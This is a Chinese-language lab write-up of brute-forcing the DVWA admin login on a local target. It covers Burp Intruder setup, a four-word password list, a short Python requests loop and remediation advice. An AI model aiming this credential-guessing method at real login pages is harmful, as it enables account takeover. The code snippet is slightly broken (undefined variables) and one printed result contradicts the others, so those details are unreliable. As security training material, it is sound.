dvwa-low-brute_force writeup
## 1. 基本信息

| 项目             | 内容                                     |
| -------------- | -------------------------------------- |
| 靶场             | DVWA (Damn Vulnerable Web Application) |
| 模块             | Brute Force（暴力破解）                      |
| Security Level | Low                                    |
| 靶机环境           | CentOS 7 + Apache + PHP 5.4 + MariaDB  |
| 测试工具           | Burp Suite、Firefox                     |
| 测试日期           | 2026-12-06                             |

## 2. 目标
通过登录框爆破出 admin 的正确密码，进入受保护页面。

## 3. 环境准备
- 靶机 IP：`192.168.73.135`
- DVWA 访问地址：`http://192.168.73.135/DVWA`
- DVWA Security 设为 `Low`
- 浏览器代理指向 Burp：`127.0.0.1:8080`
- URL：`http://192.168.73.135/DVWA/vulnerabilities/brute/`
- 工具：浏览器、Burp Suite、Python3 + requests（安装第三方库）
- 字典：`passwords.txt`（4 个常见弱口令）
- 登录状态：已登录 DVWA，security level=low

## 4. 观察与信息收集
- 登录表单字段：`username`、`password`、`Login`
- 请求方法：GET
- 请求带 Cookie：`PHPSESSID="f05oqu0b5hbhsnba5r94mvlqd5"`、`security=low`
- 失败页面提示：`Username and/or password incorrect.`
- 成功页面包含：`Welcome to the password protected area admin`
- 无验证码、无失败次数限制，无 CSRF token、无速率限制提示

## 5. 假设与验证
- 假设 1：失败提示固定，可用关键字判断成功/失败。  
    验证：手动输错一次，确认提示一致。
- 假设 2：无锁定和验证码，可连续尝试。  
    验证：连续输错 5 次，仍可继续。
- 假设 3：成功页面有独有关键字。  
	验证：手动输对密码 `admin/password`，确认关键字只在成功页出现。


## 6. 复现步骤
### 6.1手工探测
1. 浏览器访问 DVWA → 点左侧 **Brute Force**
2. 随便输 `admin` / `123`，点 Login，
3. 观察到两点：
	1. 请求为 **GET**​ 方式，参数明文出现在 URL 中：`/DVWA/vulnerabilities/brute/?username=admin&password=123&Login=Login#`
	2. 失败时页面固定返回 `Username and/or password incorrect.`
4. 连续多次输入 `admin` / `123`，点 Login，还是同样的错误回显，且没有提示登录次数限制，仍可继续。
5. 输正确账号 `admin` / `password`，返回 **Welcome to the password protected area admin**
> 结论：GET 请求、参数明文、错误回显固定，具备自动化爆破条件。

### 6.2 Burp Suite实现
#### 6.2.1 Burp 抓包
开启 Intercept，再次提交登录请求，抓到如下数据包：
```http
GET /DVWA/vulnerabilities/brute/?username=admin&password=123&Login=Login HTTP/1.1
Host: 192.168.73.135
Cookie: Cookie: security=low; PHPSESSID=f05oqu0b5hbhsnba5r94mvlqd5
```
右键 → **Send to Intruder**。

#### 6.2.2 配置 Intruder
**Positions 标签**
- 点击 Clear § 清除默认标记
- 仅选中密码值，点击 Add §：
    ```
    password=§123§
    ```
- Attack type 选择 **Sniper Attack** 

**Payloads 标签**
- Payload type：Simple list
- 填入字典：
    ```
    123456
    password
    admin
    qwerty
    ```
- 或者也可以选择 Runtime file 添加自己准备好的密码文件，进行上传

**Settings → Grep - Match**
- 勾选 Flag responses matching these expressions
- 添加匹配字符串：`Welcome to the password protected area`

#### 6.2.3 执行攻击
点击 Start attack，观察结果：

| Payload  | Length | Welcome 匹配 标签上 |
| -------- | ------ | -------------- |
| 抓包的123   | 4825   |                |
| 123456   | 4824   |                |
| password | 4868   | 1              |
| admin    | 4824   |                |
| qwerty   | 4825   |                |

`password` 一行 长度明显不同 且命中匹配串，判定为正确密码。

#### 6.2.4 验证
回到登录页输入 `admin` / `password`，成功进入受保护区域，页面返回：

```
Welcome to the password protected area admin
```

### 6.3 脚本复现
1. 浏览器登录 DVWA，设 security=low；
2. F12 抓请求，记录 URL、 表单参数、Cookie；
3. 手动输对一次，记录成功关键字；
4. 写 solve.py 复现，输出：
   [+] 成功! 用户名=admin 密码=admin
5. 关键代码：
```python
# COOKIE 的参数中间不要有空格，多个参数间用分号；隔开
COOKIE = 'PHPSESSID=5hec33rjdbbjh4d6pbm10imae5; security=low'
USERNAME = 'admin'
PASSWORDS = 'passwords.txt'

params = {"username": USERNAME, "password": password, "Login": "Login"}
r = requests.get(TARGET, params=params, headers=headers)
if "Welcome to the password protected area" in r.text:
   print("found:", pwd)
```
6. 运行脚本，密码password命中。
```bash
[-] 失败:1:123456
[+] 成功:admin：password
```

## 7. 漏洞原理
- 服务端对每次登录请求独立校验，无失败计数；
- 无速率限制、无账户锁定、无验证码，无token；
- 失败响应稳定，攻击者可自动判断成功/失败；
- 口令空间小（弱口令），字典可覆盖。

## 8. 危害说明
- 弱口令账户可被直接接管
- 结合社工字典可大幅提高命中率
- 若为管理员账户，可导致整站失陷

## 9. 修复建议
1. **强制强口令策略**：禁止弱口令注册/设置，增大口令空间，字典失效；
2. **增加失败次数限制**：同一账号/IP 连续失败 N 次后锁定一段时间。
3. **增加登录失败限速**：如每 IP 每分钟 5 次，拖慢爆破；
4. **引入验证码**：增加自动化成本，失败若干次后强制人机校验。
5. **加入 CSRF Token**：每次请求携带一次性 Token，防止重放。


## 10. 复盘与坑
- 坑 1：Burp Suite用的不够熟练，Grep-Match 开始找不到在哪里设置；
- 坑 2：写脚本的时候把Cookie参数中间留了空格，导致脚本运行失败，一直爆破不出来
- 学到：自己动手写脚本，把之前学习的Python知识给串联复习了一遍，不会的再翻笔记，真正的把知识给记住了；
- 下次改进：多多动手实操。